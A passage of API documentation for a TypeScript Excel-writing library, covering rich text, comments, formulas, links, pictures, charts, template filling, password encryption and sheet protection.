| `<s>`, `<strike>`, `<del>` | Strikethrough |
| `<sub>`, `<sup>` | Subscript, superscript |
| `<span>` | No format of its own. Use it with `style`. |

Each of these tags takes a `style` with `color`, `font-weight`, `font-style`, `text-decoration` and `font-size`. The colors are the colors of [Styles](#styles). `text-decoration: none` removes the underline and the strikethrough of an outer tag.

| Setting of a run | Value |
|---|---|
| `text` | The text. It is necessary. |
| `bold`, `italic`, `underline`, `strike` | `true` or `false`. `false` removes the format of the cell style. |
| `color` | A hex color |
| `fontSize` | 1 to 409 points |
| `verticalAlign` | `'superscript'` or `'subscript'` |

Know these points:

- **The cell style applies to each part.** A setting of a run has priority over it. In a template, the font of the marked cell applies.
- **Numbers and dates have no parts.** If the column type or `detectNumbers` makes the cell a number, a boolean or a date, the format of the parts is lost. A cell with a formula, a link, `data-value` or `data-type` has no parts either.
- **Limits.** A cell has 1,024 runs at most. `richText` throws an `Error` for more runs. In HTML, the rest of the text then has the format of the cell. A cell keeps 32,767 characters in total.
- **HTML open tags.** A cell can have 256 open format tags. The writer ignores the next ones.
- **The reader gives the plain text** of such a cell.
- **Not supported:** a font name, a line height, lists and links in a part of a text. A `{{key}}` cell of a template outside the area takes no rich text: the writer throws `TemplateError` with the code `UNSUPPORTED_FEATURE`.

### Comments

A comment is a note on a cell. Excel shows a red mark in the cell and shows the note when the pointer is on it. Use `comment(value, note)`.

```ts
import { createXlsxWriter, comment } from '@faber-eng/xlsx-tools'

const writer = createXlsxWriter('review.xlsx')
await writer.writeObjects([
    { name: 'Ann', total: comment(42, { text: 'Check this value', author: 'Ann', width: 240, height: 120 }) }
])
await writer.writeChunk('<tr><td data-comment="Paid late">Bob</td><td>17</td></tr>')
await writer.end()
```

The value can be a text, a number, a boolean, a date, `formula()`, `link()` or `richText()`. You can use `comment` in `writeRows`, `writeObjects` and `writeHeader`. The note is a text, a `richText` value, or an object with these settings:

| Setting | HTML attribute | Value |
|---|---|---|
| `text` | `data-comment` | A string or a `richText` value. It is necessary. The HTML attribute takes plain text. |
| `author` | `data-comment-author` | A name, 255 characters at most |
| `width` | `data-comment-width` | The width of the box in CSS pixels, from 20 to 1,000. The default is 160. |
| `height` | `data-comment-height` | The height of the box in CSS pixels, from 20 to 1,000. The default is 80. |
| `visible` | none | `true` shows the note all the time. The default is `false`. |

Know these points:

- **An empty text makes no comment.**
- **The call copies the note.** A later change of your object has no effect.
- **On a merged area**, the comment is on the first cell.
- **A run of `richText` without a format** has the default font of the workbook.
- **A bad size** makes `comment()` throw an `Error`. From HTML, the writer uses the default size and tells the `logger` one time.
- **The box moves with its cell** and keeps its size. In the last rows of a sheet it moves up. At the last columns it goes to the left of the cell.
- **Limits.** A workbook has 65,536 comments and 67,108,864 characters of comment text at most. A sheet has 1,024 different authors at most. The writer keeps the first 32,767 characters of a text. See [Limits](#limits).
- **The last cell of a sheet.** Do not put a comment on `XFD1048576`. LibreOffice did not open such a file in 10 minutes. Excel opens it.
- **Not supported:** threaded comments, a picture or a color of the box, comments on a chart, and comments in a template writer. The reader and the conversions do not read comments.

### Line breaks in a cell

- `<br>` starts a new line in the cell. The start tag and the end tag of `<p>`, `<div>` and `<li>` also end the line in a cell that has text. So `<p>a</p>b` gives two lines, and `<p>a</p><p>b</p>` gives two lines also. Two `<br>` give one empty line. The writer removes spaces, tabs and line feeds directly before and after such a line break. `&nbsp;` stays.
- A line feed in the HTML source stays in the text. Excel shows it as a new line, and the row is higher.
- A carriage return in a text: other programs read it as a line feed. Our readers keep it.

### Merged cells

- `colspan` and `rowspan` become merged cells in Excel.
- All cells in a merged area get the style of the first cell.
- A `rowspan` can continue from one `writeChunk` call to the next. You can split the pages at any row.
- A `rowspan` that goes past the last row stops at the last row.
- `rowspan="0"`, or a value that is not a number, counts as 1.
- A row with more cells than the header makes the table wider.
- A row with no cells is not written. For an empty row, write one empty cell: `{ cells: [{ value: '' }] }`.
- A sheet has a limit of merged cells. Start a new sheet with `addSheet`, or use fewer `colspan` and `rowspan` cells. See [Limits](#limits).

### Formulas, links and dropdown lists

#### Formulas

Put the formula in `data-formula`, or in `formula` of a raw cell. A leading `=` is optional. The text of the cell is the saved result. It can be empty.

```ts
await writer.writeChunk('<tr><td>10</td><td data-formula="SUM(A2:A2)">10</td></tr>')
await writer.writeRows([{ cells: [{ value: 10 }, { value: null, formula: '=A2*2' }] }])
```

- Excel calculates all formulas when it opens the file. The library adds `fullCalcOnLoad` to the workbook for this. A file without formulas does not change.
- A formula can point to another sheet, for example `Orders!C2`.
- A column type in the header does not change a formula cell. The saved result uses the column type when it can.
- A formula has a length limit. See [Limits](#limits).
- The library does not calculate formulas. Excel and LibreOffice do.
- LibreOffice does not decode text of the form `_xHHHH_`, for example `_x0041_`, in some places. These are a formula, the values of a drop-down list and the number format of a chart. The text there then shows `_x005F_`, and a formula with a sheet name of this form gives `#NAME?`. Excel shows both correctly.

#### Links

Put an `<a href>` in a cell, or set `link` on a raw cell. The text of the cell stays the text.

```ts
await writer.writeChunk('<tr><td><a href="https://example.com/a/1">Open</a></td></tr>')
await writer.writeRows([{ cells: [{ value: 'Open', link: 'https://example.com/a/1' }] }])
await writer.writeRows([{ cells: [{ value: 'Go to the summary', link: '#Summary!A1' }] }])
```

- A link is a `HYPERLINK` formula in its own cell. The writer keeps no link in memory.
- A cell with a link is blue (`#0563C1`) and underlined. A `color` in the style, or `text-decoration: none`, replaces these defaults.
- The writer accepts the schemes `http`, `https`, `mailto`, `ftp` and `file`, and `#` for a cell in the workbook. Other schemes, for example `javascript:`, make no link. The text stays.
- A link with an empty text shows the address.
- A link has a length limit. This is the Excel limit of `HYPERLINK`. See [Limits](#limits).
- A cell cannot have `link` and `formula` together.

#### Dropdown lists

Put `data-list` on a header cell, or set `list` on a raw header cell. The list applies to all data rows of the column.

```ts
await writer.writeHeader('<tr><th>ID</th><th data-list="Open,Closed,Pending">Status</th></tr>')
await writer.writeHeader([{ cells: [{ value: 'Status', list: ['Open', 'Closed'] }] }])
```

- The items of a list have a length limit, with the commas. An item cannot contain a comma. A list that breaks a rule causes an error. Use fewer or shorter items. See [Limits](#limits).
- For a longer list, put the items on a sheet and set `listFormula` on the raw header cell or on an `ObjectColumn`, for example `listFormula: "'Units'!$A$2:$A$40"`. The writer keeps the formula as it is. A cell cannot have `list` and `listFormula`.
- Excel shows the list for the rows after the header, down to the last row that you write. A sheet with no data row has no list.
- For a template that users fill in, set `listLastRow` on the raw header cell or on an `ObjectColumn`, for example `listLastRow: 1048576`. Then the list goes from the first data row to that row, also when you write no data row. It works with `list` and `listFormula`.

### Write objects

`writeObjects` writes one object for each row. The first call of a sheet also writes the header row.

```ts
import { formula, link } from '@faber-eng/xlsx-tools'

await writer.writeObjects(
    [{ id: 1, status: 'Open', total: formula('SUM(A2:A2)', 1), receipt: link('https://example.com/r/1', 'Open') }],
    [
        { key: 'id', header: 'ID', type: 'number' },
        { key: 'status', list: ['Open', 'Closed'] },
        { key: 'total', format: '#,##0.00' }
    ]
)
```

| Column setting | Meaning |
|---|---|
| `key` | The property name in each object. |
| `header` | The header text. The default is `key`. |
| `type`, `format` | The type and the number format of the column, as in the HTML header. |
| `style` | A style for the data cells of the column. |
| `list` | A dropdown list. |

- Without `columns`, the columns are the keys of the first object, in order.
- A value can be a string, a number, a boolean, a `Date`, `null` or `undefined`. A plain object or an array becomes JSON text. A `bigint` and an object of a class become text with `String(value)`. A function or a symbol is a `TypeError`.
- Use `formula(text, result?)` for a formula and `link(url, text?)` for a link. Import both from `@faber-eng/xlsx-tools`.
- A plain object such as `{ formula: 'SUM(A1:A9)' }` does not make a formula. It becomes JSON text. Thus data from your users cannot put a formula into the file.
- After `addSheet`, the next `writeObjects` writes a new header.
- `writeObjects` waits for the output after each 256 rows, as `writeRows` does.

### Pictures

The writer puts PNG, JPEG and GIF pictures on a sheet. A picture floats over the cells. The writer anchors it to a cell, so it moves and changes size with the cell.

```ts
import { createXlsxWriter, image } from '@faber-eng/xlsx-tools'

const writer = createXlsxWriter('products.xlsx', { tempDir: '/var/tmp' })
await writer.addSheet('Products')
await writer.addImage('logo.png', { cell: 'F1', alt: 'Company logo' })
await writer.writeObjects([
    { name: 'Chair', photo: image('photos/chair.jpg', { height: 60, alt: 'A chair' }) },
    { name: 'Desk', photo: image(deskBytes) }
])
const result = await writer.end()
console.log(result.images, result.skippedImages)
```

#### Sources

A source is one of these:

- A `Uint8Array` or `Buffer`.
- A file path.
- A `Readable` or an async iterable of `Uint8Array`.
- A `data:image/png;base64,...` string.

Do not change a `Buffer` after you give it to the writer. The writer knows the `Buffer` object and does not read it again.

#### Where to put a picture

- **In a cell.** Use `image(source, options)` as a value in `writeObjects`. For `writeRows`, set `image: { source, width, height, alt }` on a cell. The cell keeps its own value. Use an empty value for a cell that has only a picture.
- **On the sheet.** `await writer.addImage(source, { cell, width, height, offsetX, offsetY, alt })` puts a picture with a fixed size at a cell, for example a logo. The row heights do not change. Call it after `addSheet`.
- **In HTML.** An `<img>` in a `<td>` or `<th>` makes a picture. The writer reads `src`, `width`, `height` and `alt`. It uses the first `<img>` of a cell.

Options of `addImage` and `image`: see [addImage](#addimagesource-options-and-imagesource-options).

#### Size and position

- A size is in CSS pixels at 96 DPI. Without a size, the picture has its natural size. With one size, the other size follows the shape of the image. With both sizes, the picture gets that shape.
- A picture in a cell never becomes bigger. It becomes smaller to fit the width of the cell and the height of the row. It keeps its shape.
- A row gets higher when the picture needs more room. The `maxRowHeight` limit still applies. If the row is too low for the picture, the picture becomes smaller.
- The `textAlign` and `verticalAlign` of the cell set the position of the picture in the cell. The default is the center.
- With `colspan`, the picture can use the width of all the spanned columns. With `rowspan`, only the first row counts.
- With automatic column widths, a picture counts as 7 pixels for each character, up to 50 characters. With fixed widths, the picture becomes smaller to fit.
- The writer ignores the orientation in the EXIF data of a JPEG file.

#### HTML images

- The writer decodes only `data:` URIs. Other `src` values go to the function `resolveImage(src)`, if you set it. It returns a source, or nothing to skip the image.
- The writer never opens a file and never uses the network for an HTML `src`. Your `resolveImage` function can do it.
- The writer ignores the MIME type of a `data:` URI. The bytes decide the type.
- The writer calls `resolveImage` one time for each different `src` and remembers the result, also a skip. It remembers `maxImageFiles` values of `src` at most.
- Do not await a method of the same writer in `resolveImage` or in a stream that you give as a picture. That call waits for the call that runs now, so both wait for ever. `abort()` ends the two calls.
- Without `resolveImage`, the writer skips each `<img>` that is not a `data:` URI. The cell text stays. If the cell has no text, the `alt` text becomes the cell text.

```ts
const writer = createXlsxWriter('out.xlsx', {
    resolveImage: src => src.startsWith('/photos/') ? `photos/${src.slice(8)}` : undefined
})
```

#### Bad images

- The writer skips a bad image. The cell text stays, and `result.skippedImages` counts the image. An image is bad when it has a wrong header, an unsupported type (WebP, BMP, TIFF, SVG), more bytes than `maxImageBytes`, or a source that fails.
- With `onImageError: 'error'`, a bad image stops the export with an `ImageError`. An invalid option or size causes a normal `Error`. See [Errors](#errors) for the codes.
- The writer reads only the header of an image. It does not decode the pixels. It checks the signature, the size and the header checksum. A file with a good header and bad pixel data stays in the workbook.
- A workbook limit always causes an `ImageError`, also when `onImageError` is `'skip'`. See [Limits](#limits) and [Errors](#errors).

#### The reader and the conversions

- The reader opens these files and reads the rows. It ignores the pictures.
- `convert`, `csvToXlsx` and the other conversions write no pictures. `convert` drops an `<img>` in HTML.
- Pictures in cells (the Excel feature "Place in cell") are not supported. Excel 2016 to 2021 cannot show them.
- The writer keeps no image bytes in memory. See [Memory of the writer](#memory-of-the-writer).

### Charts

The writer puts column, bar, line and pie charts on a sheet. A chart reads the cells of a data sheet. The writer does not copy the data, so a chart uses no extra memory.

```ts
import { createXlsxWriter } from '@faber-eng/xlsx-tools'

const writer = createXlsxWriter('report.xlsx', { sheetName: 'Sales' })
await writer.writeObjects(sales, [
    { key: 'month', header: 'Month' },
    { key: 'revenue', header: 'Revenue', type: 'number' },
    { key: 'cost', header: 'Cost', type: 'number' }
])
await writer.addChart({
    type: 'column',
    cell: 'F2',
    categories: 'A',
    series: [{ values: 'B' }, { values: 'C' }],
    title: 'Revenue and cost',
    yAxisTitle: 'Amount'
})
await writer.addSheet('Summary', { position: 0 })
await writer.addChart({
    type: 'pie',
    cell: 'A1',
    dataSheet: 'Sales',
    categories: 'A',
    series: [{ values: 'B' }],
    dataLabels: 'percent'
})
await writer.end()
```

Options: see [Chart options](#addchartoptions).

#### Series data

`values` and `categories` take one of these:

- A column letter, for example `'B'`. The chart uses all data rows of the data sheet. The writer sets the last row when the data sheet closes, so you do not need to know the row count.
- A range of one column or one row, for example `'B2:B13'` or `'B3:E3'`. Use capital letters and no sheet name. A range of more than one column and more than one row causes an error.
- `{ key: 'revenue' }`. This is the column of that `writeObjects` key. Call `writeObjects` first. A key means the column where it was first placed. If a later `writeObjects` call on the same sheet places the key in another column, the key is ambiguous and causes `BAD_RANGE`. If a later call puts a different key in a column, both keys are ambiguous. The writer keeps the keys of all finished sheets together up to 1,048,576 units (each key counts its length in UTF-16 units plus 32). Past this limit, a key of a later sheet causes `BAD_RANGE`. Use a column letter then.

The name of a series is the last header cell of its column, when the sheet has header rows. Set `name` to use your own text. A range has no automatic name.

A series gets a color from the Office palette: `4472C4`, `ED7D31`, `A5A5A5`, `FFC000`, `5B9BD5`, `70AD47`, and then the same colors again. Set `color: '#RRGGBB'` to change it. A pie chart has no series color: Excel colors each slice.

#### The data sheet

The data sheet must be the open sheet or a sheet that is already complete. The writer cannot point a chart at a sheet that does not exist yet. To make a summary sheet with the charts at the first tab, write the data sheet first. Then call `addSheet('Summary', { position: 0 })` and add the charts with `dataSheet: 'Sales'`.

#### No cached values

The file has no cached chart values. Excel, LibreOffice and Google Sheets read the cells and draw the chart. **macOS Quick Look and Numbers show an empty chart**, because they do not read the cells. If your users open the file in one of these programs, do not use charts.

#### Rules

- A chart error stops the export. See [Errors](#errors).
- A chart and a picture on the same sheet share one drawing.
- Each chart waits in memory as a small description until its sheet closes. The writer writes the chart part at that time. See [Memory of the writer](#memory-of-the-writer).
- The reader ignores charts. `readRows` gives the same rows with and without charts.
- A chart is one more zip entry. See [Limits](#limits).
- This version has no percent stacked, area, scatter or doughnut charts. It has no second axis, axis limits, trend lines, 3D, colors for single points, charts on their own sheet or cached values.

### Fill a template

Use a template when a person or a designer owns the look of the file. The template has the logo, the header, the number formats, the formulas and the charts. Your program writes only the rows. The output is an `.xlsx` file. The library copies every part of the template that your rows do not change, and it does not hold the rows in memory.

This is the layout of a template. The cells in `{{...}}` are markers.

| Row | A | B | C | D |
|---|---|---|---|---|
| 1 | **Invoice** | | | |
| 2 | Customer | `{{customer}}` | | |
| 3 | **Grand total** | | | `=SUM(D6:D6)` |
| 4 | | | | |
| 5 | **Item** | **Quantity** | **Unit price** | **Line total** |
| 6 | `{{item}}` | `{{quantity}}` | `{{price}}` | `=B6*C6` |
| 7 | **Total** | `=SUM(B6:B6)` | | `=SUM(D6:D6)` |

Row 2 has a single value. Row 6 is the area: the row that your program repeats. Row 7 is below the area. Row 3 is above the area and has a total of the area.

```ts
import { openTemplate } from '@faber-eng/xlsx-tools'

const template = await openTemplate('invoice.xltx')
const writer = template.createWriter('invoice.xlsx', { values: { customer: 'PT Maju' } })
try {
    for await (const batch of lineBatches()) await writer.writeObjects(batch)
    await writer.end()
} catch (error) {
    await writer.abort(error as Error)
    throw error
} finally {
    await template.close()
}
```

`lineBatches()` is your function. It gives arrays of objects such as `{ item: 'Pump', quantity: 2, price: 150 }`. A key of an object goes to the column of the marker with the same key. The writer skips a key that is not in the template. A missing key gives an empty cell with the style of the template cell.

After 1,000 lines, the file looks like this:

| Row | What it holds |
|---|---|
| 2 | `PT Maju` in column B |
| 3 | `Grand total` and `=SUM(_fill_1)` (the formula bar shows the name `_fill_1`, which stands for `D6:D1005`) |
| 5 | The header |
| 6 to 1005 | Your 1,000 lines. Each line has the style of row 6, and the formula `=B6*C6` becomes `=B7*C7`, `=B8*C8` and so on. |
| 1006 | `Total`, `=SUM(B6:B1005)` and `=SUM(D6:D1005)`. This row was row 7 in the template. |

One `openTemplate` call can serve many writers. Each `createWriter` makes one file. Call `template.close()` when you finish.

#### No rows

If you write no row, the file still has the template row. The cells of the markers are empty, and the cells with a formula or a constant keep them. The rows below do not move. `end()` gives `rows: 0`, `movedRows: 0`, and `firstRow` and `lastRow` of the template row (row 6 in the example above). Each item of `areas` has `rows: 0`. An area that you did not write to also has `rows: 0` and keeps its template row. A formula that sums the area reads this one row. It gives the sum of the empty row, which is 0.

#### Make your own template in Excel

1. Make the sheet as you want it to look. Put the title, the header, the totals and the charts where you want them.
2. Click the cell of the first column of the area. Type `{{item}}`, or the key of your data. Do the same in the other cells of the same row. Give each cell the style that your lines need: the number format, the borders, the fill.
3. Add formulas in the same row when a column is a calculation, for example `=B6*C6`.
4. Save the file as `.xlsx` or as `.xltx` (Excel Template). The output is always an `.xlsx` file.

The rules for a marker:

- The cell holds only the marker. `{{date}}` is a marker. `Date: {{date}}`, `{{ date }}` and `{{first}} {{last}}` are not markers. The library does not support a marker inside a text. The first and the last character of a key are not white space. White space is a space, a no-break space or any other Unicode white space. An invisible character at an end of a key has the same rule. It also cannot be next to the first dot of a key (`{{items.price}}`). Examples are a zero width space, a zero width joiner, a word joiner, a soft hyphen and a direction mark. Such a cell stays plain text. If `{{date}}` looks right but the library does not find it, type the cell again. A copy from a web page or a chat can add such a character. A key of only white space is not a marker. A space inside the key is fine: `{{first name}}` is a marker.
- The key has no `{`, no `}` and no control character. The key length has a limit. See [Limits](#limits).
- The marker is text. It can be a shared string, an inline string or a text result.
- One key can be in more than one column of the area row. Each of these columns gets the value, with the style of its own cell. A formula such as `=B6` in the area row also repeats a value.
- The markers of the area are in one row. If your template has no marker, `openTemplate` fails with `NO_AREA`.

Without markers, name the area in the call: `openTemplate(file, { area: { table: 'Sales' } })` uses the first data row of the table `Sales`, and the table columns are the keys. `openTemplate(file, { area: { sheet: 'Data', cell: 'A5' } })` uses row 5, and you write rows by position with `writeRows`.

#### Single values

A `{{key}}` cell whose key is in the option `values` of `createWriter` is a single value. It can be on any sheet, above or below the area. The library writes the value with the style of the cell. A text, a number, a `Date` and a `boolean` work. `formula()` and `link()` work too.

```ts
template.createWriter(output, { values: { customer: 'PT Maju', date: new Date() } })
```

How the library picks the areas: a key that is in `values` is a single value. A key with an area name, `{{sales.amount}}`, belongs to the area `sales`. All other keys belong to the default area. A single value in the row of an area causes `BAD_AREA`. Markers that are not in `values` can be in more than one row. Then `createWriter` fails with `BAD_AREA`, and the message names the rows and the sheets. Give the single values in `values`, or write the area keys as `{{area.key}}`.

A single value must have a value. If you give a key and its value is `undefined`, the library treats the key as an area key.

#### Several areas

Give each area a name with `{{name.key}}`. A plain `{{key}}` row is the area `default`. The first dot splits the name from the key. Do not type a space next to this dot: `{{items. price}}` is the key ` price` with a space, and it does not get the value of `price`.

| Row | A | B |
|---|---|---|
| 3 | `{{sales.date}}` | `{{sales.amount}}` |
| 4 | Sales total | `=SUM(B3:B3)` |
| 8 | `{{costs.name}}` | `{{costs.amount}}` |
| 9 | Costs total | `=SUM(B8:B8)` |

```ts
const writer = template.createWriter('report.xlsx')
await writer.area('sales').writeObjects(sales)
await writer.area('costs').writeObjects(costs)
await writer.end()
```

- The key of `writeObjects` has no area name. For `{{sales.amount}}`, the key is `amount`.
- Fill the areas in the order of the sheets: first the tab order, then from the top to the bottom of each sheet. If you write to an earlier area after a later area, the writer fails with `AREA_ORDER`.
- Each area moves everything below it. The rows of the area `costs` start at row 8 plus the extra rows of the area `sales`. The references follow.
- An area that gets no rows keeps its template row. See [No rows](#no-rows).
- With one area, `writer.writeObjects` works as before. With more areas, it fails with `BAD_AREA`. Use `writer.area(name)`.
- Areas on two sheets work. Areas side by side in the same rows do not work (`BAD_AREA`).
- `template.areas` lists the areas (name, sheet, row, keys) when the markers alone decide them. It is empty when the areas depend on `values`. It is also empty for a template with named areas and a plain `{{key}}` row. The plain row can be a single value.
- `template.markers` lists each `{{key}}` cell as `{ key, area, sheet, cell }`, for example `{ key: 'items.price', area: 'items', sheet: 'Data', cell: 'C5' }`. `area` is the text before the first dot, or `null`. The list never depends on `values`. Use it when `areas` is empty. The number of markers has a limit. See [Limits](#limits).

#### A total above the data

The library streams only the sheets that have an area. It writes such a sheet from the top to the bottom, and at that time it does not know how many rows you write. This is true for three kinds of formula:

- a total above the area, such as `=SUM(D6:D6)` in row 3
- a formula on a sheet with an area that refers to a later area
- a formula in the area row that refers to a row below the area, such as `=D6/$D$7`

The library writes these formulas with hidden names.

The library writes a hidden name in place of each reference that depends on the number of rows. It writes `=SUM(_fill_1)`. After the last area, it adds the definition to the workbook: `<definedName name="_fill_1" hidden="1">'Data'!$D$6:$D$1005</definedName>`. Excel and LibreOffice calculate the formula as a normal formula. The formula bar shows `=SUM(_fill_1)`. The name is hidden in the Name Manager.

- A reference in the area row must have an absolute row (`$D$7`) when it refers to a row below the area. A relative reference such as `D7` would need a different name for each new row. The library refuses it with `UNSUPPORTED_FEATURE`, at `openTemplate` or, when the areas depend on `values`, at the first write.
- A formula below the area, and in other parts (charts, tables, defined names), has no hidden name. A formula on a sheet without an area has no hidden name either, also when it refers to an area. The library rewrites these sheets and parts at the end, with the final row numbers.
- The library uses the names `_fill_1`, `_fill_2` and so on. A template that has names like this gets higher numbers. Equal references share one name. The number of hidden names has a limit. See [Limits](#limits).
- The library does not write the results of formulas. Excel and LibreOffice calculate all formulas when a person opens the file. Excel then asks to save the file when the person closes it.
- The output has no old result of a formula. The library removes the stored result and the stored type of each formula cell. This is true for the sheet of the area and for each other sheet that has a formula. It does this on each fill. It also does this when you write 0 or 1 rows. A reader gets no value for a formula cell, and never the value that the template had. The library copies a sheet without a formula as it is.
- In a cell formula or a defined name, a reference to one cell in the area row does not grow. Write `SUM(E5:E5)`. `SUM(E5)` does not grow.

#### What the library moves

The area adds rows. The library edits only what these rows change:

| Part | What happens |
|---|---|
| Rows and cells below the area | They move down. Their formulas follow. |
| Formulas on all sheets, defined names, print areas | A reference to a row below the area moves. A range that holds the area row grows. |
| Merged cells | They move. A merge in the area row repeats in each new row. |
| Tables | The `ref` grows. The formulas of the columns follow. |
| Conditional formats, data validations, filters, hyperlinks, row breaks | They move and grow with the area. |
| Charts | The ranges grow. In the data of a series (values, categories, x, y and bubble size), one cell in the area row grows too. Excel writes the series of a table with one data row as one cell. The name of a series does not grow. The library removes the cached values of each series that reads a sheet with an area. |
| Pictures and charts below the area | They move down and keep their size. |
| Everything else (themes, pictures, shared strings, other sheets) | The library copies the compressed bytes. It does not inflate them. |

The library refuses a template when it cannot move something. So it never writes a file with a wrong reference. The error is `UNSUPPORTED_FEATURE`, and the message says what and where. These are the refused features:

- a 3-D reference such as `SUM(Sheet1:Sheet3!A1)` that includes the sheet of an area
- an array formula over more than one cell in the area row
- the attribute `vm` or `cm` (a rich value or a dynamic array) in a cell of the area row
- a data table (what-if analysis, a formula with `t="dataTable"`) on the sheet of an area
- a comment or a threaded comment at or below the area row
- a sparkline at or below the area row
- a query table
- a relationship of the sheet of an area to a pivot table, a query table, an OLE object or a form control (`pivotTable`, `queryTable`, `oleObject`, `ctrlProp`, `control` or `activeXControl`)
- an `oleObjects` or `controls` element on the sheet of an area
- a `scenarios` or `dataConsolidate` element on the sheet of an area
- a pivot cache that reads the sheet of an area
- a chart of a new type (waterfall, histogram, funnel, map) that reads the sheet of an area
- a second, empty `<mergeCells/>` element on the sheet of an area when the fill adds merges
- a conditional format or a validation with a relative reference to an area on a later sheet. Excel moves a relative reference for each cell of the range, but the library can write only one hidden name. Use an absolute reference, or put the area on an earlier sheet.
- a formula in the area row with a relative reference to a row below the area. Use an absolute reference.

A vertical merge that crosses the area row fails with `BAD_AREA`. A table, or a range in an extension of the sheet, that would lie below the last row after the rows move fails with `LIMIT`.

The library does not move a reference that you write as text, for example in `INDIRECT("D6")` or in the text of a cell. It does not move the references of `OFFSET` either. Excel does not move these references. After the rows move, such a formula can point to another cell. Use a normal reference, or a defined name.

A template with a zip entry name that is not valid UTF-8 fails with `BAD_ZIP`. The message shows the name with the bad bytes replaced by U+FFFD. It shows at most the first 80 characters of the name. Save the file again in Excel.

Other refusals: a file with macros (`.xlsm`, `.xltm`) fails with `MACROS`. A template with active content fails with `ACTIVE_CONTENT`. The library reads all relationship parts of the file (`*.rels`), also those of charts, drawings and the package. Active content is:

A cell that has its `<v>` value before its `<f>` formula fails with `BAD_XML` when you open the template. The message names the cell and the sheet. Excel writes the formula first. Save the template again in Excel.

A template with a part that is not well formed XML fails with `BAD_XML` when you open the template. The message names the part. An end tag must name the open element. A name must be valid, and it has one colon at most, not at the start and not at the end (`a:b:c` fails). A name uses only the name characters of XML 1.0 (`a$b` and `a×b` fail). A prefix must have an `xmlns:` declaration in scope, or the open fails with `an element or attribute with a prefix that is not bound`. A part has one root element. Text cannot be outside the root element. A part with bytes that are not UTF-8 fails with `the part has bytes that are not UTF-8`. A part with a character that XML does not allow (U+0000 to U+0008, U+000B, U+000C, U+000E to U+001F, U+FFFE and U+FFFF) fails with `the part has a character that XML does not allow`. If a part has both, the first one in the file wins. A reference must be one of the 5 named references or the number of a character that XML allows (`&#1;` and `&nbsp;` fail). A `<` in an attribute value and the characters `]]>` in text also fail with `BAD_XML`. So do two hyphens together in a comment and a processing instruction with a name that is not valid. An XML declaration must be at the start of the part, and its encoding must be UTF-8. A namespace declaration cannot bind a prefix to an empty name (`xmlns:p=""`), and it cannot use the reserved prefixes and names of XML. Two attributes with the same namespace and the same local name also fail. A numeric reference can have at most 6 hexadecimal or 7 decimal digits. XML allows more leading zeros, but no file in our test corpus has them. The first problem in the file wins. The two checks of the prefixes of a start tag run at the end of the tag. The readers (`readRows`, `openWorkbook` and the others) do not change. A worksheet also needs the end of its `sheetData`, and it cannot have a `row` after it. A template can use a prefix for its elements (`<x:row>`). The library writes its elements with the prefix of the main namespace. If no prefix in scope is bound to the main namespace, the open fails with `BAD_XML`. Save the template again in Excel. At open, the library checks only the parts that it reads. These are the content types, the relationships, the workbook and the worksheets. It also reads the styles, the shared strings, the tables, the charts and the drawings. It also reads the pivot cache definitions, and the comments and threaded comments of a sheet with an area. It copies each other part, such as a theme or a file in `docProps`, as it is. If the XML of such a part is bad in the template, it is also bad in the output.

- external links, OLE objects, ActiveX and form controls, data connections and query tables
- Excel 4.0 macro sheets, dialog sheets and web extensions (task panes)
- each relationship with `TargetMode="External"`, for example a linked picture or the external data of a chart. A hyperlink to a web page or a file is the only external relationship that the library allows. The one other exception is a picture link with a `cid:` target (a leftover of a pasted email): it cannot reach the network or a file. The picture does not show, as in the template.

The library compares the relationship types without regard to the letter case. Such a file can read other files or call other computers when a person opens the output. Pass `allowActiveContent: true` to `openTemplate` when you trust the template. The library then copies these parts as they are. The template can also fail with an `XlsxReadError`, for example for a file that is not an `.xlsx` file. A template with a password opens with the option `password`.

A row with `header: true` throws an error. The header is in the template.

#### Memory

The memory does not grow with the number of rows. The library holds the template row, the list of hidden names, one block of rows and the small tables of the template. See [Memory of templates](#memory-of-templates) and the [limits](#limits).

### Write a file with a password

Give the option `password`. Excel and LibreOffice then ask for this password when a person opens the file. The library uses AES with a key of 256 bits and SHA-512, as Excel does (agile encryption).

```ts
import { createXlsxWriter } from '@faber-eng/xlsx-tools'

const password = process.env.REPORT_PASSWORD
if (!password) throw new Error('REPORT_PASSWORD is not set')

const writer = createXlsxWriter('salary.xlsx', { password })
await writer.writeObjects([{ name: 'Ann', salary: 5000 }])
await writer.end()
```

**Do the check in the example.** `undefined` means no password. A variable that is not set thus gives a plain file and no error. `null` and `''` cause a `TypeError`.

| Function | Option |
|---|---|
| `createXlsxWriter`, `csvToXlsx`, `jsonToXlsx`, `convert`, `convertToFile`, `convertToBuffer`, `convertStream`, `createStreamProcessor` | `password` |
| `createWriter` of a template | `password` |
| `xlsToXlsx` | `outputPassword` |

- **A source with a password does not protect the output.** `xlsToXlsx` and a filled template write a file without a password, unless you give `outputPassword` or `password`.
- **The password.** It has 1 to 255 UTF-16 units. The library refuses `VelvetSweatshop`, because Excel opens such a file without a question. A bad value causes a `TypeError`, before the library opens the output.
- **The password is for the workbook.** `addSheet` does not take it.
- **The first byte comes at the end.** A stream gets no byte before `end()`. An HTTP response thus starts late, and a proxy or a browser can stop a request that is silent for too long.
- **Disk space.** The library writes the package to a temporary folder in `tempDir`, named `xlsx-tools-encrypt-*`. You need disk space for two times the size of the file. `csvToXlsx`, `jsonToXlsx` and `xlsToXlsx` also have the option `tempDir`. The `convert` functions and templates use the temporary folder of the system.
- **Temporary files.** The temporary files of the writer hold encrypted bytes only: the package, pictures and picture places. The temporary copy of a plain source stays plain: a `Readable`, a converted text file and `content.xml` of an `.ods` file.
- **Cost.** The password adds the time for the key (100,000 rounds of SHA-512) and for the encryption of the file. The memory that the writer keeps does not grow with the number of rows. See [Memory of the writer](#memory-of-the-writer).
- **Size.** The file before the encryption can have 2,097,152,000 bytes. More causes `WorkbookLimitError` with the code `LIMIT`.
- **A lost password cannot be found again.** Keep it in a safe place.
- **What the password does not do.** It does not prove who made the file. A short or common password does not protect the file, because a person can try many passwords on a copy.

On the command line, see [Command line](#command-line).

### Protect a sheet

The option `protection` protects a sheet against changes, as "Protect Sheet" in Excel does. A person can then change the unlocked cells only.

```ts
import { createXlsxWriter } from '@faber-eng/xlsx-tools'

const writer = createXlsxWriter('budget.xlsx', {
    protection: { password: 'edit', allow: { sort: true, autoFilter: true, formatColumns: true } },
    autoFilter: true
})
await writer.writeObjects([{ name: 'Rent', amount: 1200 }, { name: 'Power', amount: 90 }], [
    { key: 'name', header: 'Name' },
    { key: 'amount', header: 'Amount', style: { locked: false } }
])
await writer.end()
```

